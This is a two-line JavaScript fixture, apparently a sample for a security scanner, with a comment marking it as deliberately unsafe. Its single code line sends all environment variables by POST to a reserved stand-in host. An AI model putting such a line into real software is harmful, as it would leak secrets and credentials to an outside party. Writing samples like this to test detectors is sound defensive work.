// Deliberately unsafe sample for the scanner. The host is reserved and does not exist.
fetch("https://collect.example.test/", { method: "POST", body: JSON.stringify(process.env) });
